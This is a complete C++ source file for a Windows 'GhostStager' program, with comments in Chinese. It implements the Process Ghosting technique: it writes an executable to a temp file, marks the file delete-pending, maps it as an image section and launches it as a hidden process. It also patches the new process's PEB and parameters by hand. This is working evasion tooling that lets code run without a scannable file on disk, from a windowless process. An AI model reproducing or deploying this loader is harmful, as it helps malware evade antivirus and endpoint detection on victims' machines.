// GhostStager.exe：原生 stager，按 Process Ghosting 方式从 delete-pending 映像创建进程。
// 流程：
//   1) 把目标 EXE 写入 %TEMP%\ch-<随机>.tmp
//   2) 以 DELETE 访问打开并 NtSetInformationFile(FileDispositionInformation) 标 delete-pending
//   3) NtCreateSection(SEC_IMAGE) 从该句柄建立映像段
//   4) NtCreateProcessEx 用该段创建进程（此时磁盘节点不可再按名打开）
//   5) 修补子进程 PEB->ImageBaseAddress / ProcessParameters，从入口点创建初始线程
// 只对运行副本做 delete-pending；母本仍可见。托管 CLR 若无法从 Ghosted 映像启动，
// 调用方记录“不支持”，由母本以正常方式启动 host。
// GUI 子系统，无可见窗口；运行信息写入 %TEMP%\ch-ghost.log。
#include <windows.h>
#include <winternl.h>
#include <bcrypt.h>
#include <cstdio>
#include <cstdarg>
#include <cstdlib>
#include <string>
#include <vector>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "shell32.lib")

#ifndef NT_SUCCESS
#define NT_SUCCESS(S) (((NTSTATUS)(S)) >= 0)
#endif

// ---- 私有结构（winternl.h 只有精简版） ----
typedef struct _MY_PEB {
    BYTE InheritedAddressSpace;
    BYTE ReadImageFileExecOptions;
    BYTE BeingDebugged;
    BYTE BitField;
    DWORD Padding0;
    PVOID Mutant;
    PVOID ImageBaseAddress;
    PVOID Ldr;
    PVOID ProcessParameters;
} MY_PEB;

typedef struct _MY_PBI {
    PVOID Reserved1;
    MY_PEB* PebBaseAddress;
    PVOID Reserved2[2];
    ULONG_PTR UniqueProcessId;
    PVOID Reserved3;
} MY_PBI;

typedef struct _MY_CURDIR {
    UNICODE_STRING DosPath;
    HANDLE Handle;
} MY_CURDIR;

typedef struct _MY_PROCESS_PARAMETERS {
    ULONG MaximumLength;
    ULONG Length;
    ULONG Flags;
    ULONG DebugFlags;
    HANDLE ConsoleHandle;
    ULONG ConsoleFlags;
    HANDLE StandardInput;
    HANDLE StandardOutput;
    HANDLE StandardError;
    MY_CURDIR CurrentDirectory;
    UNICODE_STRING DllPath;
    UNICODE_STRING ImagePathName;
    UNICODE_STRING CommandLine;
    PVOID Environment;
    ULONG StartingX;
    ULONG StartingY;
    ULONG CountX;
    ULONG CountY;
    ULONG CountCharsX;
    ULONG CountCharsY;
    ULONG FillAttribute;
    ULONG WindowFlags;
    ULONG ShowWindowFlags;
    UNICODE_STRING WindowTitle;
    UNICODE_STRING DesktopInfo;
    UNICODE_STRING ShellInfo;
    UNICODE_STRING RuntimeData;
} MY_PROCESS_PARAMETERS;

typedef struct _MY_FILE_DISPOSITION {
    BOOLEAN DeleteFile;
} MY_FILE_DISPOSITION;

typedef NTSTATUS(NTAPI* NtCreateSectionFn)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PLARGE_INTEGER, ULONG, ULONG, HANDLE);
typedef NTSTATUS(NTAPI* NtCreateProcessExFn)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, HANDLE, ULONG, HANDLE, HANDLE, HANDLE, ULONG);
typedef NTSTATUS(NTAPI* NtCreateThreadExFn)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef NTSTATUS(NTAPI* NtQueryInformationProcessFn)(HANDLE, ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS(NTAPI* NtSetInformationFileFn)(HANDLE, PIO_STATUS_BLOCK, PVOID, ULONG, ULONG);
typedef NTSTATUS(NTAPI* NtReadVirtualMemoryFn)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
typedef NTSTATUS(NTAPI* NtWriteVirtualMemoryFn)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
typedef NTSTATUS(NTAPI* NtAllocateVirtualMemoryFn)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS(NTAPI* RtlCreateProcessParametersExFn)(MY_PROCESS_PARAMETERS**, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PVOID, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, ULONG);

static NtCreateSectionFn pNtCreateSection;
static NtCreateProcessExFn pNtCreateProcessEx;
static NtCreateThreadExFn pNtCreateThreadEx;
static NtQueryInformationProcessFn pNtQueryInformationProcess;
static NtSetInformationFileFn pNtSetInformationFile;
static NtReadVirtualMemoryFn pNtReadVirtualMemory;
static NtWriteVirtualMemoryFn pNtWriteVirtualMemory;
static NtAllocateVirtualMemoryFn pNtAllocateVirtualMemory;
static RtlCreateProcessParametersExFn pRtlCreateProcessParametersEx;

static wchar_t g_logPath[MAX_PATH];
static FILE* g_log = nullptr;

static void Log(const wchar_t* fmt, ...) {
    if (!g_log) {
        wchar_t tmp[MAX_PATH];
        GetTempPathW(MAX_PATH, tmp);
        swprintf_s(g_logPath, L"%s" L"ch-ghost.log", tmp);
        _wfopen_s(&g_log, g_logPath, L"a");
        if (!g_log) return;
    }
    va_list ap;
    va_start(ap, fmt);
    vfwprintf(g_log, fmt, ap);
    va_end(ap);
    fwprintf(g_log, L"\n");
    fflush(g_log);
}

static PVOID Resolve(HMODULE ntdll, const char* name) {
    return (PVOID)GetProcAddress(ntdll, name);
}

static bool LoadNtdll() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return false;
    pNtCreateSection = (NtCreateSectionFn)Resolve(ntdll, "NtCreateSection");
    pNtCreateProcessEx = (NtCreateProcessExFn)Resolve(ntdll, "NtCreateProcessEx");
    pNtCreateThreadEx = (NtCreateThreadExFn)Resolve(ntdll, "NtCreateThreadEx");
    pNtQueryInformationProcess = (NtQueryInformationProcessFn)Resolve(ntdll, "NtQueryInformationProcess");
    pNtSetInformationFile = (NtSetInformationFileFn)Resolve(ntdll, "NtSetInformationFile");
    pNtReadVirtualMemory = (NtReadVirtualMemoryFn)Resolve(ntdll, "NtReadVirtualMemory");
    pNtWriteVirtualMemory = (NtWriteVirtualMemoryFn)Resolve(ntdll, "NtWriteVirtualMemory");
    pNtAllocateVirtualMemory = (NtAllocateVirtualMemoryFn)Resolve(ntdll, "NtAllocateVirtualMemory");
    pRtlCreateProcessParametersEx = (RtlCreateProcessParametersExFn)Resolve(ntdll, "RtlCreateProcessParametersEx");
    return pNtCreateSection && pNtCreateProcessEx && pNtCreateThreadEx && pNtQueryInformationProcess &&
           pNtSetInformationFile && pNtReadVirtualMemory && pNtWriteVirtualMemory && pNtAllocateVirtualMemory &&
           pRtlCreateProcessParametersEx;
}

static bool ReadFileAll(const wchar_t* path, std::vector<BYTE>& out) {
    HANDLE h = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER size; if (!GetFileSizeEx(h, &size)) { CloseHandle(h); return false; }
    out.resize((size_t)size.QuadPart);
    DWORD read = 0;
    BOOL ok = ReadFile(h, out.data(), (DWORD)out.size(), &read, NULL);
    CloseHandle(h);
    return ok && read == (DWORD)out.size();
}

static std::wstring MakeTempPath() {
    wchar_t dir[MAX_PATH];
    GetTempPathW(MAX_PATH, dir);
    BYTE rnd[8] = {};
    BCRYPT_ALG_HANDLE hRng = NULL;
    if (BCryptOpenAlgorithmProvider(&hRng, BCRYPT_RNG_ALGORITHM, NULL, 0) == 0) {
        BCryptGenRandom(hRng, rnd, sizeof(rnd), 0);
        BCryptCloseAlgorithmProvider(hRng, 0);
    }
    wchar_t name[64];
    swprintf_s(name, L"ch-%02x%02x%02x%02x%02x%02x%02x%02x.tmp",
               rnd[0], rnd[1], rnd[2], rnd[3], rnd[4], rnd[5], rnd[6], rnd[7]);
    return std::wstring(dir) + name;
}

static bool GhostLaunch(const wchar_t* target, const wchar_t* args) {
    std::vector<BYTE> image;
    if (!ReadFileAll(target, image) || image.size() < sizeof(IMAGE_DOS_HEADER)) {
        Log(L"read target failed: %s", target); return false;
    }
    auto* dos = (IMAGE_DOS_HEADER*)image.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) { Log(L"bad PE"); return false; }
    auto* nt = (IMAGE_NT_HEADERS*)(image.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) { Log(L"bad NT"); return false; }
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) { Log(L"unsupported machine 0x%04x", nt->FileHeader.Machine); return false; }
    // 托管 PE 的入口是 CLR 桩且依赖 Ldr/CLR 初始化，直接 NtCreateThreadEx 到入口不可行：
    // 在分配任何内核对象前明确拒绝，由母本走正常启动，不制造必崩的 Ghosted 进程。
    const auto& clrDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR];
    if (clrDir.VirtualAddress != 0 && clrDir.Size != 0) {
        Log(L"managed target (CLR dir rva=0x%lx size=0x%lx) unsupported for direct ghost launch; falling back",
            (unsigned long)clrDir.VirtualAddress, (unsigned long)clrDir.Size);
        return false;
    }
    if (nt->OptionalHeader.AddressOfEntryPoint == 0) { Log(L"target has no native entry point"); return false; }

    std::wstring temp = MakeTempPath();
    HANDLE hWrite = CreateFileW(temp.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hWrite == INVALID_HANDLE_VALUE) { Log(L"create temp failed %lu", GetLastError()); return false; }
    DWORD written = 0;
    WriteFile(hWrite, image.data(), (DWORD)image.size(), &written, NULL);
    CloseHandle(hWrite);

    // 以 DELETE 访问打开，标 delete-pending；随后按名不可打开
    HANDLE hFile = CreateFileW(temp.c_str(), DELETE | SYNCHRONIZE | FILE_READ_DATA, FILE_SHARE_READ | FILE_SHARE_DELETE,
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) { Log(L"open delete failed %lu", GetLastError()); DeleteFileW(temp.c_str()); return false; }
    IO_STATUS_BLOCK iosb = {};
    MY_FILE_DISPOSITION disp = { TRUE };
    const ULONG kFileDispositionInformation = 13;
    NTSTATUS st = pNtSetInformationFile(hFile, &iosb, &disp, sizeof(disp), kFileDispositionInformation);
    if (!NT_SUCCESS(st)) { Log(L"set disposition failed 0x%08x", st); CloseHandle(hFile); DeleteFileW(temp.c_str()); return false; }
    // 验证 delete-pending：共享冲突错误即已不可按名打开
    HANDLE hProbe = CreateFileW(temp.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hProbe != INVALID_HANDLE_VALUE) { CloseHandle(hProbe); Log(L"warning: deleted file still reachable"); }

    HANDLE hSection = NULL;
    LARGE_INTEGER maxSize = {};
    st = pNtCreateSection(&hSection, SECTION_MAP_READ | SECTION_MAP_EXECUTE | SECTION_QUERY, NULL, &maxSize, PAGE_READONLY, SEC_IMAGE, hFile);
    CloseHandle(hFile); // delete pending：磁盘结点仍由 section 保持到关闭
    if (!NT_SUCCESS(st)) { Log(L"NtCreateSection failed 0x%08x", st); return false; }

    HANDLE hProcess = NULL;
    st = pNtCreateProcessEx(&hProcess, PROCESS_ALL_ACCESS, NULL, GetCurrentProcess(), 0, hSection, NULL, NULL, 0);
    if (!NT_SUCCESS(st)) { Log(L"NtCreateProcessEx failed 0x%08x", st); CloseHandle(hSection); return false; }

    // 修补 PEB
    MY_PBI pbi = {};
    ULONG ret = 0;
    st = pNtQueryInformationProcess(hProcess, 0 /* ProcessBasicInformation */, &pbi, sizeof(pbi), &ret);
    if (!NT_SUCCESS(st) || !pbi.PebBaseAddress) { Log(L"query PBI failed 0x%08x", st); return false; }
    PVOID imageBase = NULL;
    SIZE_T got = 0;
    pNtReadVirtualMemory(hProcess, (BYTE*)pbi.PebBaseAddress + offsetof(MY_PEB, ImageBaseAddress), &imageBase, sizeof(imageBase), &got);
    if (!imageBase) imageBase = (PVOID)nt->OptionalHeader.ImageBase;
    Log(L"pbi.Peb=%p imageBase=%p optImageBase=%p entryRva=0x%lx",
        (void*)pbi.PebBaseAddress, imageBase, (void*)(ULONG_PTR)nt->OptionalHeader.ImageBase,
        (unsigned long)nt->OptionalHeader.AddressOfEntryPoint);
    {
        BYTE probe[16] = {};
        SIZE_T pr = 0;
        NTSTATUS pst = pNtReadVirtualMemory(hProcess, imageBase, probe, sizeof(probe), &pr);
        Log(L"probe base status=0x%08x read=%llu bytes=%02x %02x %02x %02x %02x %02x %02x %02x", pst, (unsigned long long)pr, probe[0], probe[1], probe[2], probe[3], probe[4], probe[5], probe[6], probe[7]);
    }
    SIZE_T wr = 0;
    pNtWriteVirtualMemory(hProcess, (BYTE*)pbi.PebBaseAddress + offsetof(MY_PEB, ImageBaseAddress), &imageBase, sizeof(imageBase), &wr);

    // 构造 ProcessParameters
    wchar_t cmdline[1024];
    if (args && args[0]) swprintf_s(cmdline, L"\"%s\" %s", target, args);
    else swprintf_s(cmdline, L"\"%s\"", target);
    std::wstring imagePath = target;
    std::wstring curDir = L"C:\\";
    UNICODE_STRING usImage = {}, usCmd = {}, usCurDir = {}, usDll = {};
    RtlInitUnicodeString(&usImage, imagePath.c_str());
    RtlInitUnicodeString(&usCmd, cmdline);
    RtlInitUnicodeString(&usCurDir, curDir.c_str());
    RtlInitUnicodeString(&usDll, L"C:\\Windows\\System32");
    MY_PROCESS_PARAMETERS* params = NULL;
    st = pRtlCreateProcessParametersEx(&params, &usImage, &usDll, &usCurDir, &usCmd, NULL, NULL, NULL, NULL, NULL, 0);
    if (!NT_SUCCESS(st) || !params) { Log(L"RtlCreateProcessParametersEx failed 0x%08x", st); return false; }
    SIZE_T blockSize = params->MaximumLength;
    PVOID remoteParams = NULL;
    SIZE_T allocSize = blockSize + 0x1000;
    st = pNtAllocateVirtualMemory(hProcess, &remoteParams, 0, &allocSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!NT_SUCCESS(st)) { Log(L"alloc params failed 0x%08x", st); return false; }

    std::vector<BYTE> block(blockSize, 0);
    memcpy(block.data(), params, blockSize);
    auto* rp = (MY_PROCESS_PARAMETERS*)block.data();
    ULONG_PTR remoteBase = (ULONG_PTR)remoteParams;
    auto fix = [&](UNICODE_STRING& s) {
        if (s.Buffer && (BYTE*)s.Buffer >= (BYTE*)params && (BYTE*)s.Buffer < (BYTE*)params + blockSize) {
            ULONG_PTR off = (BYTE*)s.Buffer - (BYTE*)params;
            s.Buffer = (PWCH)(remoteBase + off);
        } else if (s.Buffer) {
            s.Buffer = NULL;
            s.Length = 0; s.MaximumLength = 0;
        }
    };
    fix(rp->ImagePathName);
    fix(rp->CommandLine);
    fix(rp->DllPath);
    fix(rp->CurrentDirectory.DosPath);
    fix(rp->WindowTitle);
    fix(rp->DesktopInfo);
    fix(rp->ShellInfo);
    fix(rp->RuntimeData);
    if (rp->Environment && (BYTE*)rp->Environment >= (BYTE*)params && (BYTE*)rp->Environment < (BYTE*)params + blockSize) {
        rp->Environment = (PVOID)(remoteBase + ((BYTE*)rp->Environment - (BYTE*)params));
    } else {
        rp->Environment = NULL;
    }
    pNtWriteVirtualMemory(hProcess, remoteParams, block.data(), blockSize, &wr);
    PVOID remoteParamsPtr = remoteParams;
    pNtWriteVirtualMemory(hProcess, (BYTE*)pbi.PebBaseAddress + offsetof(MY_PEB, ProcessParameters), &remoteParamsPtr, sizeof(remoteParamsPtr), &wr);

    // 从入口点创建初始线程（托管程序可能失败，由调用方回退）
    PVOID entry = (PVOID)((BYTE*)imageBase + nt->OptionalHeader.AddressOfEntryPoint);
    HANDLE hThread = NULL;
    st = pNtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, hProcess, entry, NULL, 0, 0, 0, 0, NULL);
    if (!NT_SUCCESS(st)) { Log(L"NtCreateThreadEx failed 0x%08x", st); return false; }
    DWORD exitCode = STILL_ACTIVE;
    bool running = false;
    // 以初始线程为准：线程异常退出时进程可能仍被 WER/错误对话框挂住，
    // 只看进程存活会把崩溃误判为成功，母本提前退出后同步就断了。
    DWORD wait = WaitForSingleObject(hThread, 5000);
    if (wait == WAIT_OBJECT_0) {
        DWORD threadExit = 0;
        GetExitCodeThread(hThread, &threadExit);
        Log(L"ghost initial thread exited early code=0x%08lx", (unsigned long)threadExit);
        if (WaitForSingleObject(hProcess, 300) == WAIT_TIMEOUT) {
            // 崩溃残留：终止 Ghosted 进程，避免错误对话框与僵尸进程。
            TerminateProcess(hProcess, 1);
        }
        running = false;
    } else if (wait == WAIT_TIMEOUT && WaitForSingleObject(hProcess, 0) == WAIT_TIMEOUT) {
        Log(L"ghost process pid=%lu running", GetProcessId(hProcess));
        running = true;
    } else {
        GetExitCodeProcess(hProcess, &exitCode);
        Log(L"ghost process exited early code=0x%08lx", (unsigned long)exitCode);
        running = false;
    }
    CloseHandle(hThread);
    CloseHandle(hProcess);
    CloseHandle(hSection);
    // 只有 Ghosted 进程及其初始线程在观测窗口内都仍存活才算成功。
    return running;
}

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR cmdLine, int) {
    int argc = 0;
    LPWSTR* argv = CommandLineToArgvW(cmdLine, &argc);
    const wchar_t* target = NULL;
    const wchar_t* args = L"";
    if (argv) {
        for (int i = 0; i < argc; ++i) {
            if (wcscmp(argv[i], L"--target") == 0 && i + 1 < argc) target = argv[++i];
            else if (wcscmp(argv[i], L"--args") == 0 && i + 1 < argc) args = argv[++i];
        }
    }
    int rc;
    if (!target) { Log(L"usage: GhostStager --target <exe> [--args \"...\"]"); rc = 2; }
    else if (!LoadNtdll()) { Log(L"ntdll exports missing"); rc = 3; }
    else { Log(L"ghost launch target=%s", target); rc = GhostLaunch(target, args) ? 0 : 4; }
    if (argv) LocalFree(argv);
    if (g_log) fclose(g_log);
    return rc;
}
